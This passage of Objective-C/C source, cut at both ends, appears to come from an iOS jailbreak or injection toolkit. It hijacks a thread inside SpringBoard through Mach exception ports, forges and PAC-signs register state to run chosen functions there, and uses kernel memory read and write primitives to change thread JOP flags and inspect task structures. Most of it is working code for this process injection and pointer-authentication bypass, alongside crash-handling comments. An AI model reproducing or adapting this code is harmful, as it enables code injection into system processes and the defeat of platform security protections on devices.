    // four of them and a publish makes 7 to 11 calls, so 28 to 44 synchronous
    // NSLogs per publish, each formatting into a 1KB buffer and going out
    // through os_log. NSLog is a write, not a memcpy, and it is the reason
    // [SB-CALL] showed the crossings at a third of a millisecond each while the
    // wall clock per call was two and a half.
    //
    // Deleted rather than gated. A gate needs an environment lookup or a new
    // global, and either adds state to the one function that must not gain any:
    // this is where the mutex lives that every crossing in the process
    // serialises behind. A diagnostic that cannot pay for itself is not worth a
    // branch here.
    //
    // Nothing was lost. Every fault case on this path is still unconditional:
    // wait1 TIMEOUT, wait1 REJECT non-live state, wait2 TIMEOUT, and the
    // restore_trojan_thread lines.
    const uint64_t tCallStart = rc_now_us();
    if (!wait_exception(g_RC_secondExceptionPort, &exc, newTimeout, false)) {
        RC_FAIL_DIAG("stable/%s wait1 TIMEOUT (call=0x%llx bor=%d)",
                     name ?: "?", (unsigned long long)g_RC_callThreadAddr, (int)g_RC_borrowedCallThread);
        RC_DIAG("stable/%s wait1 TIMEOUT (new thread didn't hit 0x301 park?)", name ?: "(addr-call)");
        printf("[%s:%d] Don't receive first exception on new thread\n", __FUNCTION__, __LINE__);
        g_RC_crossingPoisoned = true;
        g_RC_wedgeKeepPorts = true;
        g_RC_success = false;
        return 0;
    }

    // This is the guard that saved SpringBoard on 2026-09-26: the port handed us
    // an all-zero state, and we used to sign pc=<real fn>/lr=0x401 onto it and
    // reply. getpid then ran (leaf, no stack needed) and RET 0x401 aborted the
    // process with SIGKILL / CODESIGNING "Invalid Page". A zeroed state is never
    // the parked 0x301 thread — drop the session instead of replying.
    if (!exception_state_is_sane(&exc)) {
        RC_FAIL_DIAG("stable/%s wait1 non-live pc=0x%llx sp=0x%llx fl=0x%x",
                     name ?: "?",
                     (unsigned long long)native_strip(exc.threadState.__pc),
                     (unsigned long long)native_strip(exc.threadState.__sp),
                     (unsigned)exc.flavor);
        RC_DIAG("stable/%s wait1 REJECT non-live state (pc=0x%llx sp=0x%llx flavor=%u) — not replying",
                name ?: "(addr-call)",
                (unsigned long long)native_strip(exc.threadState.__pc),
                (unsigned long long)native_strip(exc.threadState.__sp),
                (unsigned)exc.flavor);
        g_RC_crossingPoisoned = true;
        g_RC_wedgeKeepPorts = true;
        g_RC_success = false;
        return 0;
    }

    // The fault has to be one of our sentinels.
    //
    // The synthetic thread is parked on 0x301 when it is created and on 0x401
    // between calls, so the only faults that belong to this engine are those
    // two addresses. A fault anywhere else means the thread faulted on its own
    // -- inside the function that was called, or on a pointer that was not
    // valid.
    //
    // Replying to such a fault would resume the thread from a state that
    // belongs to a different call, and it would execute at an address nobody
    // chose. That is a dead SpringBoard: the crash of 2026-11-10 18:30:31 is
    // exactly that, a fault at a PC with a stray bit in it, which the kernel
    // answers with SIGKILL and "Invalid Page".
    //
    // So the sentinel is checked. A fault that is not one of them poisons the
    // crossing instead of being replied to: the session stops, the overlay
    // goes quiet, and the process that draws the overlay stays alive.
    {
        const uint64_t faultPC = native_strip(exc.threadState.__pc);
        if (faultPC != FAKE_PC_TROJAN && faultPC != FAKE_LR_TROJAN) {
            RC_FAIL_DIAG("stable/%s fault pc=0x%llx lr=0x%llx (call=0x%llx bor=%d)",
                         name ?: "?",
                         (unsigned long long)faultPC,
                         (unsigned long long)native_strip(exc.threadState.__lr),
                         (unsigned long long)g_RC_callThreadAddr,
                         (int)g_RC_borrowedCallThread);
            RC_DIAG("stable/%s wait1 UNEXPECTED fault pc=0x%llx (expected 0x%x or 0x%x) — poisoning the crossing",
                    name ?: "(addr-call)",
                    (unsigned long long)faultPC,
                    (unsigned)FAKE_PC_TROJAN,
                    (unsigned)FAKE_LR_TROJAN);
            g_RC_crossingPoisoned = true;
            // The thread is still in there, parked on whatever it faulted on,
            // and the ports are the only way it can be reached. Keep them.
            g_RC_wedgeKeepPorts = true;
            g_RC_success = false;
            return 0;
        }
    }

    const uint32_t w1Fl = (uint32_t)exc.threadState.__flags;
    const uint32_t w1Cpsr = (uint32_t)exc.threadState.__cpsr;
    exc.threadState.__x[0] = x0;
    exc.threadState.__x[1] = x1;
    exc.threadState.__x[2] = x2;
    exc.threadState.__x[3] = x3;
    exc.threadState.__x[4] = x4;
    exc.threadState.__x[5] = x5;
    exc.threadState.__x[6] = x6;
    exc.threadState.__x[7] = x7;
    // Cyanide/Fl0rk: ALWAYS sign with trojanThreadAddr (PAC gadget context),
    // even though the exception arrives on the synthetic call thread.
    // Signing with callThreadAddr produced uncatchable RET→0x401 SIGBUS.
    const uint64_t tW1Done = rc_now_us();
    uint64_t signer = rc_thread_has_disabled_user_jop(g_RC_callThreadAddr)
        ? g_RC_callThreadAddr
        : g_RC_trojanThreadAddr;
    sign_state(signer, &exc.threadState, pcAddr, FAKE_LR_TROJAN);
    if (gIsPACSupported &&
        (!exc.threadState.__pc || exc.threadState.__pc == (uint64_t)-1 ||
         !exc.threadState.__lr || exc.threadState.__lr == (uint64_t)-1)) {
        RC_FAIL_DIAG("stable/%s pac fail pc=0x%llx lr=0x%llx",
                     name ?: "?",
                     (unsigned long long)exc.threadState.__pc,
                     (unsigned long long)exc.threadState.__lr);
        RC_DIAG("stable/%s remote_pac failed (pc=0x%llx lr=0x%llx) — poisoning crossing",
                name ?: "(addr-call)",
                (unsigned long long)exc.threadState.__pc,
                (unsigned long long)exc.threadState.__lr);
        g_RC_crossingPoisoned = true;
        g_RC_wedgeKeepPorts = true;
        g_RC_success = false;
        return 0;
    }
    const uint64_t tSignDone = rc_now_us();
    uint32_t preCallFlags = 0, postCallFlags = 0, troFlags = 0;
    if (!terminus_is_active() && off_thread_machine_flags != 0 && gIsPACSupported && !pac_remote_oracle_ready()) {
        if (is_kaddr_valid(g_RC_callThreadAddr)) {
            preCallFlags = kread32(g_RC_callThreadAddr + off_thread_machine_flags);
            if ((preCallFlags & g_RC_disableJopMask) == 0) {
                (void)rc_disable_user_jop(g_RC_callThreadAddr);
            }
            postCallFlags = kread32(g_RC_callThreadAddr + off_thread_machine_flags);
        }
        if (is_kaddr_valid(g_RC_trojanThreadAddr)) {
            troFlags = kread32(g_RC_trojanThreadAddr + off_thread_machine_flags);
        }
    }
    rc_prepare_exception_reply(g_RC_callThreadAddr);
    reply_with_state(&exc, &exc.threadState);

    if (timeout < 0) {
        // The caller does not want the return value. Two reasons a call lands
        // here, and they differ in what is left behind.
        //
        // RC_TIMEOUT_CLEANUP is pthread_exit: the function never returns, the
        // thread is gone, and nothing is pending afterwards.
        //
        // RC_TIMEOUT_NORET is an ordinary function whose return value nobody
        // reads. The thread runs it now and faults at 0x401 when it returns,
        // and that fault stays in the port for the next crossing to pick up.
        // The state left behind is the one a waited call leaves as well: one
        // pending fault at 0x401, thread parked, nothing to clean up.
        //
        // What is saved is the second delivery. A waited call pays for the
        // function's own return fault and then for the reply that re-parks
        // the thread, which faults a second time so the next call has
        // something to pick up. Not waiting leaves the return fault pending
        // instead, and the next call picks that up. One delivery per call
        // instead of two, with the same end state either way.
        if (timeout == RC_TIMEOUT_CLEANUP) {
            printf("[%s:%d] Trojan thread cleanup\n", __FUNCTION__, __LINE__);
        }
        rc_note_call_cost(tCallStart, tW1Done, tSignDone);
        return 0;
    }

    ExceptionMessage exc2;
    if (!wait_exception(g_RC_secondExceptionPort, &exc2, newTimeout, false)) {
        RC_FAIL_DIAG("stable/%s wait2 TIMEOUT (call=0x%llx bor=%d)",
                     name ?: "?", (unsigned long long)g_RC_callThreadAddr, (int)g_RC_borrowedCallThread);
        RC_DIAG("stable/%s wait2 TIMEOUT", name ?: "(addr-call)");
        printf("[%s:%d] Don't receive second exception on new thread (name=%s) — resync\n",
               __FUNCTION__, __LINE__, name ?: "(addr-call)");
        // The thread was resumed with LR = 0x401. It must not be left holding an
        // exception nobody will read, and the queue must not be left holding a
        // result the next call will mistake for its own. Reap and re-park if the
        // fault is only late; otherwise latch the crossing so that nothing hijacks
        // the thread again out of step. See rc_resync_trojan_after_wait2_timeout.
        if (!rc_resync_trojan_after_wait2_timeout(name)) {
            g_RC_crossingPoisoned = true;
            // The thread is STILL on the sentinel, so the ports have to stay.
            //
            // This latch was only being set by fail_after_creator_park, which is an
            // init-failure helper that this path never goes near -- so a session
            // poisoned here looked un-wedged to everything downstream. And the very
            // next thing such a session does is give up: after three consecutive
            // failures SpringBoardOverlay.m calls abandon_remote_call(), which
            // destroys both exception ports. That is the crash, exactly -- a live
            // thread in SpringBoard sitting on LR = 0x401 with the catcher removed,
            // which is the fault every report shows, and it is why
            // consecutiveCrashCount kept climbing after the previous fix stopped
            // the next hijack.
            g_RC_wedgeKeepPorts = true;
        }
        // From here it is best-effort.
        g_RC_success = false;
        return 0;
    }
    uint64_t retValue = exc2.threadState.__x[0];
    uint64_t retPC = native_strip(exc2.threadState.__pc);
    if (retPC != FAKE_LR_TROJAN || (name && strcmp(name, "getpid") == 0 && retValue == 0)) {
        char thDiff[200];
        size_t tdPos = 0;
        thDiff[0] = '\0';
        if (is_kaddr_valid(g_RC_trojanThreadAddr) && is_kaddr_valid(g_RC_callThreadAddr)) {
            for (uint32_t off = 0x40U; off < 0x280U && tdPos + 24 < sizeof(thDiff); off += 4U) {
                if (rc_is_known_thread_slot(off)) continue;
                uint64_t tq = kread64(g_RC_trojanThreadAddr + (off & ~7ULL));
                uint64_t cq = kread64(g_RC_callThreadAddr + (off & ~7ULL));
                if (is_kaddr_valid(tq) || is_kaddr_valid(cq)) continue;
                uint32_t tv = kread32(g_RC_trojanThreadAddr + off);
                uint32_t cv = kread32(g_RC_callThreadAddr + off);
                if (tv != cv && tv < 0x10000U && cv < 0x10000U) {
                    int m = snprintf(thDiff + tdPos, sizeof(thDiff) - tdPos,
                                     "%s%x:%x/%x", tdPos ? " " : "", off, tv, cv);
                    if (m > 0) tdPos += (size_t)m;
                }
            }
        }
        RC_FAIL_DIAG("stable/%s wait2 anomaly pc=0x%llx code=0x%llx/0x%llx call=0x%llx bor=%d f=%x->%x/%x w=%x/%x->%x/%x td=[%s]",
                     name ?: "?",
                     (unsigned long long)retPC,
                     (unsigned long long)exc2.codeFirst,
                     (unsigned long long)exc2.codeSecond,
                     (unsigned long long)g_RC_callThreadAddr,
                     (int)g_RC_borrowedCallThread,
                     preCallFlags, postCallFlags, troFlags,
                     w1Fl, w1Cpsr, (uint32_t)exc2.threadState.__flags, (uint32_t)exc2.threadState.__cpsr,
                     thDiff);
        RC_DIAG("stable/%s wait2 anomaly pc=0x%llx lr=0x%llx x0=0x%llx exc=%u",
                name ?: "?",
                (unsigned long long)retPC,
                (unsigned long long)native_strip(exc2.threadState.__lr),
                (unsigned long long)retValue,
                (unsigned)exc2.exception);
        if (retPC != FAKE_LR_TROJAN) {
            if (g_RC_borrowedCallThread && is_kaddr_valid(g_RC_callThreadAddr)) {
                if (g_RC_borrowedCandOrigFlagsValid &&
                    g_RC_borrowedCandOrigFlagsThread == g_RC_callThreadAddr &&
                    off_thread_machine_flags != 0) {
                    kwrite32(g_RC_callThreadAddr + off_thread_machine_flags, g_RC_borrowedCandOrigFlags);
                    g_RC_borrowedCandOrigFlagsValid = false;
                    g_RC_borrowedCandOrigFlagsThread = 0;
                }
                arm_thread_state64_internal restore = g_RC_callOriginalState;
                rc_prepare_exception_reply(g_RC_callThreadAddr);
                reply_with_state(&exc2, &restore);
                g_RC_borrowedCallThread = false;
                memset(&g_RC_callOriginalState, 0, sizeof(g_RC_callOriginalState));
                g_RC_callThreadAddr = 0;
                g_RC_crossingPoisoned = true;
                g_RC_wedgeKeepPorts = false;
                g_RC_success = false;
                return 0;
            }
            g_RC_crossingPoisoned = true;
            g_RC_wedgeKeepPorts = true;
            g_RC_success = false;
            return 0;
        }
    }
    // Re-park: reply keeps thread blocked in exception until next hijack.
    rc_prepare_exception_reply(g_RC_callThreadAddr);
    reply_with_state(&exc2, &exc2.threadState);
    rc_note_call_cost(tCallStart, tW1Done, tSignDone);
    if (remote_call_should_log_result(name, true))
        printf("[%s:%d] %s func's retValue = 0x%llx(%llu)\n", __FUNCTION__, __LINE__, name ?: "(addr-call)", retValue, retValue);
    return retValue;
}

static bool restore_trojan_thread_timeout(arm_thread_state64_internal *state, int maxWaitMS)
{
    bool canRestoreFlags = (g_RC_trojanOrigFlagsValid &&
                            g_RC_trojanOrigFlagsThread == g_RC_trojanThreadAddr &&
                            off_thread_machine_flags != 0 &&
                            is_kaddr_valid(g_RC_trojanThreadAddr));
    bool canSuspendViaCallThread = (canRestoreFlags &&
                                    g_RC_creatingExtraThread &&
                                    is_kaddr_valid(g_RC_callThreadAddr) &&
                                    !g_RC_crossingPoisoned &&
                                    MACH_PORT_VALID(g_RC_secondExceptionPort) &&
                                    g_RC_pid != 0 &&
                                    rc_local_sym("thread_suspend") != 0 &&
                                    rc_local_sym("thread_resume") != 0);
    mach_port_t trojanPort = MACH_PORT_NULL;
    bool deallocTrojanPort = false;
    if (canSuspendViaCallThread) {
        trojanPort = terminus_is_active()
            ? MACH_PORT_NULL
            : (mach_port_t)task_find_port_for_thread(g_RC_taskAddr, g_RC_trojanThreadAddr);
        if (trojanPort == MACH_PORT_NULL && rc_local_sym("mach_thread_self") != 0) {
            uint64_t selfPort = do_remote_call_temp(100, "mach_thread_self", 0, 0, 0, 0, 0, 0, 0, 0);
            if (g_RC_success && selfPort != 0 && selfPort != (uint64_t)-1) {
                trojanPort = (mach_port_t)selfPort;
                deallocTrojanPort = true;
            } else {
                g_RC_success = true;
            }
        }
    }

    ExceptionMessage exc;
    int restoreTimeoutMS = maxWaitMS > 0 ? maxWaitMS : (g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 20000);
    if (restoreTimeoutMS < 500) restoreTimeoutMS = 500;
    RC_DIAG("restore_trojan_thread waiting firstExceptionPort timeout=%dms", restoreTimeoutMS);
    if (!wait_exception(g_RC_firstExceptionPort, &exc, restoreTimeoutMS, false)) {
        RC_FAIL_DIAG("restore_trojan_thread wait TIMEOUT %dms", restoreTimeoutMS);
        RC_DIAG("restore_trojan_thread wait TIMEOUT %dms", restoreTimeoutMS);
        printf("[%s:%d] Failed to receive exception while restoring within %dms\n",
               __FUNCTION__, __LINE__, restoreTimeoutMS);
        return false;
    }

    bool suspended = false;
    if (canSuspendViaCallThread && trojanPort != MACH_PORT_NULL) {
        uint64_t suspRet = do_remote_call_stable(200, "thread_suspend", (uint64_t)trojanPort, 0, 0, 0, 0, 0, 0, 0);
        suspended = (g_RC_success && suspRet == 0);
        if (!suspended) {
            g_RC_success = true;
        }
    }

    RC_DIAG("restore_trojan_thread caught excPC=0x%llx excLR=0x%llx — restoring original PC=0x%llx LR=0x%llx",
            (unsigned long long)native_strip(exc.threadState.__pc),
            (unsigned long long)native_strip(exc.threadState.__lr),
            (unsigned long long)native_strip(state->__pc),
            (unsigned long long)native_strip(state->__lr));
    state->__flags = exc.threadState.__flags;
    bool stripOriginal = rc_thread_has_disabled_user_jop(g_RC_trojanThreadAddr);
    uint64_t restorePC = stripOriginal ? native_strip(state->__pc) : state->__pc;
    uint64_t restoreLR = stripOriginal ? native_strip(state->__lr) : state->__lr;
    sign_state(g_RC_trojanThreadAddr, state, restorePC, restoreLR);
    rc_prepare_exception_reply(g_RC_trojanThreadAddr);
    reply_with_state(&exc, state);

    if (suspended) {
        kwrite32(g_RC_trojanThreadAddr + off_thread_machine_flags, g_RC_trojanOrigFlags);
        g_RC_trojanOrigFlagsValid = false;
        g_RC_trojanOrigFlagsThread = 0;
        (void)do_remote_call_stable(200, "thread_resume", (uint64_t)trojanPort, 0, 0, 0, 0, 0, 0, 0);
        if (deallocTrojanPort &&
            rc_local_sym("task_self_trap") != 0 &&
            rc_local_sym("mach_port_deallocate") != 0) {
            uint64_t targetTaskPort = do_remote_call_stable(200, "task_self_trap", 0, 0, 0, 0, 0, 0, 0, 0);
            if (g_RC_success && targetTaskPort != 0 && targetTaskPort != (uint64_t)-1) {
                (void)do_remote_call_stable(200, "mach_port_deallocate", targetTaskPort, (uint64_t)trojanPort, 0, 0, 0, 0, 0, 0);
            } else {
                g_RC_success = true;
            }
        }
        RC_DIAG("restore_trojan_thread restored origFlags=0x%x via suspend/resume port=0x%x",
                g_RC_trojanOrigFlags, (unsigned)trojanPort);
    } else if (canRestoreFlags) {
        kwrite32(g_RC_trojanThreadAddr + off_thread_machine_flags, g_RC_trojanOrigFlags);
        g_RC_trojanOrigFlagsValid = false;
        g_RC_trojanOrigFlagsThread = 0;
        RC_DIAG("restore_trojan_thread restored origFlags=0x%x directly", g_RC_trojanOrigFlags);
    }
    RC_DIAG("restore_trojan_thread reply sent — original thread resumed");
    return true;
}

bool restore_trojan_thread(arm_thread_state64_internal *state)
{
    return restore_trojan_thread_timeout(state, 0);
}

void abandon_remote_call(void) {
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    abandon_remote_call_internal();
    pthread_mutex_unlock(&g_universal_ipc_mutex);
}

// After creator reply parks the hijacked thread at FAKE_PC 0x101, any fail
// path MUST restore original state before tearing local ports down. Calling
// abandon alone leaves SpringBoard (often main) stuck at 0x101 → WATCHDOG.
static void fail_after_creator_park(RemoteCallInitFailure why, int targetPid)
{
    remote_call_note_init_failure(why, targetPid);
    bool wedged = false;
    if (!g_RC_creatorParkAbortedUnchanged && g_RC_trojanThreadAddr && g_RC_firstExceptionPort) {
        int restoreWaitMS = g_RC_crossingPoisoned ? 1000 : 0;
        if (!restore_trojan_thread_timeout(&g_RC_originalState, restoreWaitMS)) {
            printf("[%s:%d] restore after FAKE_PC park failed — SB may WATCHDOG\n",
                   __FUNCTION__, __LINE__);
            wedged = true;
        }
    }
    // abandon_remote_call() destroys both exception ports. When the restore above
    // failed there is still a live thread inside SpringBoard, still parked on one of
    // our sentinels, and those two ports are the only thing between it and an
    // unhandled EXC_BAD_ACCESS -- which is a dead SpringBoard, not a watchdog.
    //
    // Destroying the receive right is enough to cause that even though the kernel
    // keeps the port object alive: SpringBoard holds a reference to it, so the port
    // does not die, but with no receive right left there is nowhere to deliver the
    // exception. The kernel then treats it as unhandled and the thread takes a
    // SIGBUS. Three crash reports from this machine are that fault, at PC = 0x401,
    // the sentinel this thread is parked on.
    //
    // So latch it. A wedged thread costs a watchdog on the next respawn; taking the
    // catcher away costs the process the overlay is drawn in.
    g_RC_wedgeKeepPorts = wedged;
    if (wedged) {
        printf("[%s:%d] trojan thread wedged on a sentinel — KEEPING both exception ports armed\n",
               __FUNCTION__, __LINE__);
    }
    // abandon_remote_call takes the IPC mutex; init_remote_call does not hold it here.
    abandon_remote_call();
}

// Forward declaration for abandon/destroy fast exit helper.
static bool rc_synthetic_thread_still_in_target(uint64_t taskAddr, uint64_t threadAddr, int maxAttempts);
static bool rc_try_kill_parked_synthetic_thread(int waitTimeoutMS, int pollAttempts);

static bool rc_release_parked_call_thread(int waitTimeoutMS, int pollAttempts)
{
    if (!g_RC_taskAddr || !g_RC_callThreadAddr || !g_RC_trojanThreadAddr ||
        !MACH_PORT_VALID(g_RC_secondExceptionPort)) {
        return false;
    }
    if (g_RC_borrowedCallThread) {
        ExceptionMessage exc;
        if (!wait_exception(g_RC_secondExceptionPort, &exc, waitTimeoutMS, false)) {
            return false;
        }
        if (!exception_state_is_sane(&exc)) {
            return false;
        }
        const uint64_t faultPC = native_strip(exc.threadState.__pc);
        if (faultPC != FAKE_PC_TROJAN && faultPC != FAKE_LR_TROJAN) {
            return false;
        }
        arm_thread_state64_internal restore = g_RC_callOriginalState;
        restore.__flags = exc.threadState.__flags;
        uint64_t restoreSigner = rc_thread_has_disabled_user_jop(g_RC_callThreadAddr)
            ? g_RC_callThreadAddr
            : g_RC_trojanThreadAddr;
        bool stripCall = rc_thread_has_disabled_user_jop(restoreSigner);
        uint64_t restorePC = stripCall ? native_strip(restore.__pc) : restore.__pc;
        uint64_t restoreLR = stripCall ? native_strip(restore.__lr) : restore.__lr;
        sign_state(restoreSigner, &restore, restorePC, restoreLR);
        rc_prepare_exception_reply(g_RC_callThreadAddr);
        reply_with_state(&exc, &restore);
        if (g_RC_borrowedCandOrigFlagsValid &&
            g_RC_borrowedCandOrigFlagsThread == g_RC_callThreadAddr &&
            off_thread_machine_flags != 0) {
            kwrite32(g_RC_callThreadAddr + off_thread_machine_flags, g_RC_borrowedCandOrigFlags);
            g_RC_borrowedCandOrigFlagsValid = false;
            g_RC_borrowedCandOrigFlagsThread = 0;
        }
        g_RC_borrowedCallThread = false;
        memset(&g_RC_callOriginalState, 0, sizeof(g_RC_callOriginalState));
        RC_DIAG("restored borrowed call thread 0x%llx to original state",
                (unsigned long long)g_RC_callThreadAddr);
        return true;
    }
    return rc_try_kill_parked_synthetic_thread(waitTimeoutMS, pollAttempts);
}

void abandon_remote_call_internal(void) {
    if (g_RC_vphoneBridge) {
        g_RC_vphoneBridge = false;
        g_RC_success = false;
        g_RC_pid = 0;
        g_RC_threadList = [NSMutableArray new];
        return;
    }

    // Before abandoning a call thread parked on 0x301/0x401 inside target,
    // restore it (if borrowed) or ask synthetic thread to exit cleanly.
    if (g_RC_creatingExtraThread && g_RC_callThreadAddr && g_RC_taskAddr &&
        MACH_PORT_VALID(g_RC_secondExceptionPort) && g_RC_trojanThreadAddr &&
        !g_RC_crossingPoisoned) {
        if (rc_release_parked_call_thread(400, 25)) {
            g_RC_callThreadAddr = 0;
        }
    }

    // If the synthetic call thread is still in target, keep both exception
    // ports alive in this process rather than dropping receive rights while it
    // sits on 0x401.
    if (g_RC_callThreadAddr && g_RC_taskAddr &&
        rc_synthetic_thread_still_in_target(g_RC_taskAddr, g_RC_callThreadAddr, 5)) {
        g_RC_wedgeKeepPorts = true;
        NSLog(@"[PUSH-KEEP] abandon: synthetic call thread 0x%llx still in target — keeping both exception ports armed",
              (unsigned long long)g_RC_callThreadAddr);
    }
    if (g_RC_wedgeKeepPorts) {
        printf("[%s:%d] wedged trojan — keeping both exception ports alive and armed\n",
               __FUNCTION__, __LINE__);
        NSLog(@"[PUSH-KEEP] abandon: keeping both exception ports alive and armed (wedged trojan)");
        g_RC_firstExceptionPort = MACH_PORT_NULL;
        g_RC_secondExceptionPort = MACH_PORT_NULL;
    } else {
        destroy_exception_port(g_RC_firstExceptionPort);
        destroy_exception_port(g_RC_secondExceptionPort);
        g_RC_firstExceptionPort = MACH_PORT_NULL;
        g_RC_secondExceptionPort = MACH_PORT_NULL;
    }
    if (g_RC_dummyThread) pthread_cancel(g_RC_dummyThread);
    if (MACH_PORT_VALID(g_RC_dummyThreadMach)) {
        mach_port_deallocate(mach_task_self_, g_RC_dummyThreadMach);
    }
    clear_remote_shmem_cache();
    vm_clear_range_cache();
    (void)reap_dead_port_names("abandon_remote_call");
    g_RC_taskAddr = 0;
    g_RC_firstExceptionPortAddr = 0;
    g_RC_secondExceptionPortAddr = 0;
    g_RC_dummyThread = NULL;
    g_RC_dummyThreadMach = MACH_PORT_NULL;
    g_RC_dummyThreadAddr = 0;
    g_RC_dummyThreadTro = 0;
    g_RC_selfThreadAddr = 0;
    g_RC_selfThreadCtid = 0;
    g_RC_vmMap = 0;
    g_RC_callThreadAddr = 0;
    g_RC_trojanThreadAddr = 0;
    g_RC_pid = 0;
    g_RC_success = false;
    g_RC_creatingExtraThread = false;
    g_RC_borrowedCallThread = false;
    g_RC_borrowedCandOrigFlagsValid = false;
    g_RC_borrowedCandOrigFlagsThread = 0;
    g_RC_trojanOrigFlagsValid = false;
    g_RC_trojanOrigFlagsThread = 0;
    memset(&g_RC_callOriginalState, 0, sizeof(g_RC_callOriginalState));
    g_RC_vphoneBridge = false;
    g_RC_trojanMem = 0;
    g_RC_threadList = [NSMutableArray new];
    pac_invalidate_thread_keys();
}

int destroy_remote_call(void) {
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    int res = destroy_remote_call_internal();
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

// Is the synthetic call thread still linked into the target's thread list?
//
// The thread lives inside the target (SpringBoard) and sits parked on one of our
// sentinels between crossings: it faults at 0x401, we reply with the same state,
// it faults at 0x401 again. Those faults are delivered to the second exception
// port, so that port is the only thing between "the thread is blocked in the
// kernel" and "SpringBoard takes an unhandled EXC_BAD_ACCESS and dies".
//
// The answer comes from the target's own task_struct, read through the kernel
// read primitive. A thread that is still linked into the task is still inside
// SpringBoard, and destroying the ports while it is there is the SIGBUS at
// pc=0x401 that the crash report shows.
//
// An empty list means the target is gone -- the thread died with it -- or that
// the read missed. The second case is the dangerous one, so an empty list is
// only believed after a second, independent scan agrees.
static bool rc_synthetic_thread_still_in_target(uint64_t taskAddr, uint64_t threadAddr, int maxAttempts)
{
    if (!taskAddr || !threadAddr) return false;
    if (maxAttempts <= 0) maxAttempts = 25;

    int cleanMisses = 0;
    for (int attempt = 0; attempt < maxAttempts; attempt++) {
        bool cleanComplete = false;
        NSArray<NSNumber *> *threads = collect_all_task_threads_checked(taskAddr, &cleanComplete);
        if (threads.count == 0 || !cleanComplete) {
            // Never believe an empty or truncated thread-list walk; retry instead
            // of falsely declaring the target thread gone.
            cleanMisses = 0;
            usleep(20000);
            continue;
        }
        bool found = false;
        for (NSNumber *n in threads) {
            if (n.unsignedLongLongValue == threadAddr) { found = true; break; }
        }
        if (!found) {
            cleanMisses++;
            if (cleanMisses >= 2 &&
                (!is_kaddr_valid(threadAddr) || thread_get_task(threadAddr) != taskAddr)) {
                return false;
            }
            usleep(20000);
            continue;
        }
        cleanMisses = 0;
        // Still there. The unwind that pthread_exit started needs a moment to
        // finish before it leaves the task's thread list.
        usleep(20000);
    }
    return true;
}

static bool rc_try_kill_parked_synthetic_thread(int waitTimeoutMS, int pollAttempts)
{
    if (!g_RC_taskAddr || !g_RC_callThreadAddr || !g_RC_trojanThreadAddr ||
        !MACH_PORT_VALID(g_RC_secondExceptionPort)) {
        return false;
    }
    uint64_t exitAddr = rc_local_sym("pthread_exit");
    if (!exitAddr) return false;

    ExceptionMessage exc;
    if (!wait_exception(g_RC_secondExceptionPort, &exc, waitTimeoutMS, false)) {
        return false;
    }
    if (!exception_state_is_sane(&exc)) {
        return false;
    }
    const uint64_t faultPC = native_strip(exc.threadState.__pc);
    if (faultPC != FAKE_PC_TROJAN && faultPC != FAKE_LR_TROJAN) {
        return false;
    }

    exc.threadState.__x[0] = 0;
    uint64_t exitSigner = rc_thread_has_disabled_user_jop(g_RC_callThreadAddr)
        ? g_RC_callThreadAddr
        : g_RC_trojanThreadAddr;
    sign_state(exitSigner, &exc.threadState, exitAddr, FAKE_LR_TROJAN);
    if (!terminus_is_active() && gIsPACSupported &&
        (!exc.threadState.__pc || exc.threadState.__pc == (uint64_t)-1 ||
         !exc.threadState.__lr || exc.threadState.__lr == (uint64_t)-1)) {
        return false;
    }
    rc_prepare_exception_reply(g_RC_callThreadAddr);
    reply_with_state(&exc, &exc.threadState);

    return !rc_synthetic_thread_still_in_target(g_RC_taskAddr, g_RC_callThreadAddr, pollAttempts);
}

int destroy_remote_call_internal(void) {
    if (g_RC_vphoneBridge) {
        g_RC_vphoneBridge = false;
        g_RC_pid = 0;
        g_RC_success = false;
        g_RC_threadList = [NSMutableArray new];
        return 0;
    }

    if (!remote_call_has_local_state()) {
        clear_remote_shmem_cache();
        (void)reap_dead_port_names("destroy_remote_call");
        g_RC_success = false;
        g_RC_threadList = [NSMutableArray new];
        return 0;
    }

    int prevFloor = g_RC_stableExceptionTimeoutFloorMS;
    g_RC_stableExceptionTimeoutFloorMS = 1000;

    if (g_RC_trojanMem && !g_RC_crossingPoisoned) {
        do_remote_call_stable(500, "munmap", g_RC_trojanMem, PAGE_SIZE, 0, 0, 0, 0, 0, 0);
        g_RC_trojanMem = 0;
    }
    if (g_RC_creatingExtraThread) {
        if (g_RC_crossingPoisoned || !rc_release_parked_call_thread(1500, 35)) {
            if (g_RC_callThreadAddr && g_RC_taskAddr &&
                rc_synthetic_thread_still_in_target(g_RC_taskAddr, g_RC_callThreadAddr, 15)) {
                g_RC_wedgeKeepPorts = true;
                NSLog(@"[PUSH-KEEP] destroy: call thread 0x%llx is still parked — keeping both exception ports armed",
                      (unsigned long long)g_RC_callThreadAddr);
            }
        } else {
            g_RC_callThreadAddr = 0;
        }
    }
    else {
        // The hijacked thread is restored here and the first exception port is
        // how it gets its original state back. When the restore fails the thread
        // stays parked on 0x101 inside SpringBoard, so that port has to stay
        // armed for it -- same crash, other sentinel.
        //
        // A session that is already wedged is not retried: the restore has
        // already failed once, it costs the full restore timeout, and the
        // outcome does not change. What matters is that the ports survive.
        if (g_RC_wedgeKeepPorts) {
            NSLog(@"[PUSH-KEEP] destroy: session already wedged — skipping the restore, keeping both exception ports armed");
        } else if (!restore_trojan_thread(&g_RC_originalState)) {
            g_RC_wedgeKeepPorts = true;
            NSLog(@"[PUSH-KEEP] destroy: restore_trojan_thread failed — the hijacked thread is still parked — keeping both exception ports armed");
        }
    }
    g_RC_stableExceptionTimeoutFloorMS = prevFloor;

    // Same rule as abandon: a thread that is still parked on a sentinel needs its
    // ports. destroy normally reaches here with the original thread already restored,
    // in which case there is nothing to protect and this is false.
    if (g_RC_wedgeKeepPorts) {
        printf("[%s:%d] wedged trojan — keeping both exception ports alive and armed\n",
               __FUNCTION__, __LINE__);
        NSLog(@"[PUSH-KEEP] destroy: keeping both exception ports alive and armed (wedged trojan)");
        // Nulled, not destroyed: the receive right stays in this task, so the
        // port stays armed for a thread that may still fault into it. Destroying
        // it is what turns the next fault into a SIGBUS in SpringBoard.
        g_RC_firstExceptionPort = MACH_PORT_NULL;
        g_RC_secondExceptionPort = MACH_PORT_NULL;
    } else {
        destroy_exception_port(g_RC_firstExceptionPort);
        destroy_exception_port(g_RC_secondExceptionPort);
